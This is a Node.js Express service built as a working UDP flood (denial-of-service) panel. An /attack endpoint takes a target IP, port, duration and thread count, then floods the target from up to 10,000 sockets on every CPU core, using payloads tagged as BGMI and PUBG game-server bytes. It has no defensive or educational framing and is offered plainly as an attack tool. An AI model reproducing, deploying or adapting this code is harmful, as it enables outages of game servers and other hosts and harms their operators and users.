const express = require('express');
const dgram = require('dgram');
const cluster = require('cluster');
const os = require('os');

const app = express();
app.use(express.json());

// ============================================
// MAX POWER CONFIGURATION
// ============================================
const CONFIG = {
    // Use all CPU cores
    workers: os.cpus().length,
    
    // Attack settings
    packetSize: 3,           // 3 bytes = MAX PPS
    burstSize: 500,          // Packets per loop
    maxThreads: 10000,       // Max concurrent threads
    maxDuration: 300,        // Max attack duration (seconds)
    
    // Anti-detection
    randomizePorts: false,
    jitter: false,
    
    // Game-specific payloads
    bgmiMagic: Buffer.from([0x16, 0x9e, 0x56, 0xc2]),
    pubgMagic: Buffer.from([0xa1, 0xb2, 0xc3, 0xd4]),
};

// ============================================
// CLUSTER MODE - USE ALL CPU CORES
// ============================================
if (cluster.isMaster) {
    console.log(`🔥 MASTER: Running on ${CONFIG.workers} cores`);
    console.log(`💪 MAX POWER MODE ACTIVE`);
    
    for (let i = 0; i < CONFIG.workers; i++) {
        cluster.fork();
    }
    
    cluster.on('exit', (worker) => {
        console.log(`Worker ${worker.process.pid} died, restarting...`);
        cluster.fork();
    });
} else {
    // ============================================
    // WORKER PROCESS - HANDLES ATTACKS
    // ============================================
    
    // Store active attacks
    const activeAttacks = new Map();
    
    // Generate appropriate payload for target
    function getPayload(target, method = 'BGMI') {
        const size = method === 'MAX_PPS' ? 3 : 1400;
        const payload = Buffer.alloc(size);
        
        if (method === 'BGMI' || method === 'PUBG') {
            const magic = method === 'BGMI' ? CONFIG.bgmiMagic : CONFIG.pubgMagic;
            for (let i = 0; i < magic.length && i < size; i++) {
                payload[i] = magic[i];
            }
        }
        
        // Fill remaining with random data
        for (let i = 4; i < size; i++) {
            payload[i] = Math.floor(Math.random() * 256);
        }
        
        return payload;
    }
    
    // UDP Flood Attack
    function launchUDPAttack(ip, port, duration, threads, method) {
        const attackId = `${ip}:${port}:${Date.now()}`;
        const sockets = [];
        const payload = getPayload(ip, method);
        const endTime = Date.now() + (duration * 1000);
        let totalPackets = 0;
        
        // Create multiple sockets per thread for max concurrency
        for (let i = 0; i < threads; i++) {
            const socket = dgram.createSocket('udp4');
            
            // Maximize socket performance
            socket.setBroadcast(true);
            socket.setRecvBufferSize(16 * 1024 * 1024);
            socket.setSendBufferSize(16 * 1024 * 1024);
            
            sockets.push(socket);
        }
        
        console.log(`💀 ATTACK: ${ip}:${port} | Duration: ${duration}s | Threads: ${threads} | Method: ${method}`);
        
        // Attack loop
        function sendPackets(socket) {
            if (Date.now() >= endTime) {
                socket.close();
                return;
            }
            
            // Burst send for max throughput
            for (let i = 0; i < CONFIG.burstSize; i++) {
                socket.send(payload, port, ip, (err) => {
                    if (!err) totalPackets++;
                });
            }
            
            setImmediate(() => sendPackets(socket));
        }
        
        // Launch all threads
        for (const socket of sockets) {
            sendPackets(socket);
        }
        
        activeAttacks.set(attackId, {
            target: `${ip}:${port}`,
            endTime,
            sockets,
            getPacketCount: () => totalPackets
        });
        
        return attackId;
    }
    
    function stopAttack(ip, port) {
        for (const [id, attack] of activeAttacks) {
            if (attack.target === `${ip}:${port}`) {
                for (const socket of attack.sockets) {
                    try { socket.close(); } catch(e) {}
                }
                activeAttacks.delete(id);
                return true;
            }
        }
        return false;
    }
    
    // ============================================
    // API ENDPOINTS
    // ============================================
    
    // Health check
    app.get('/health', (req, res) => {
        res.json({
            status: 'healthy',
            worker: process.pid,
            active_attacks: activeAttacks.size,
            uptime: process.uptime()
        });
    });
    
    // Attack endpoint - MAX POWER
    app.post('/attack', (req, res) => {
        try {
            let { ip, port, duration, threads = 1000, method = 'BGMI' } = req.body;
            
            // Validation
            if (!ip || !port || !duration) {
                return res.status(400).json({ 
                    success: false, 
                    error: 'Missing ip, port, or duration' 
                });
            }
            
            port = parseInt(port);
            duration = parseInt(duration);
            threads = Math.min(parseInt(threads), CONFIG.maxThreads);
            
            if (duration > CONFIG.maxDuration) {
                return res.status(400).json({ 
                    success: false, 
                    error: `Duration max ${CONFIG.maxDuration} seconds` 
                });
            }
            
            // Launch attack
            const attackId = launchUDPAttack(ip, port, duration, threads, method);
            
            // Auto cleanup after duration
            setTimeout(() => {
                stopAttack(ip, port);
            }, duration * 1000);
            
            res.json({
                success: true,
                attack_id: attackId,
                target: `${ip}:${port}`,
                duration: duration,
                threads: threads,
                method: method,
                workers: CONFIG.workers,
                message: `💀🔥 MAX POWER attack launched on ${ip}:${port}`
            });
            
        } catch (err) {
            res.status(500).json({ success: false, error: err.message });
        }
    });
    
    // Stop attack
    app.post('/stop', (req, res) => {
        const { ip, port } = req.body;
        
        if (stopAttack(ip, port)) {
            res.json({ success: true, message: `Attack stopped on ${ip}:${port}` });
        } else {
            res.json({ success: false, message: 'No active attack found' });
        }
    });
    
    // Stats
    app.get('/stats', (req, res) => {
        res.json({
            active_attacks: activeAttacks.size,
            workers: CONFIG.workers,
            max_threads: CONFIG.maxThreads,
            uptime: process.uptime(),
            memory: process.memoryUsage()
        });
    });
    
    // Start worker
    const PORT = process.env.PORT || 8080;
    app.listen(PORT, '0.0.0.0', () => {
        console.log(`💪 Worker ${process.pid} ready on port ${PORT}`);
    });
}
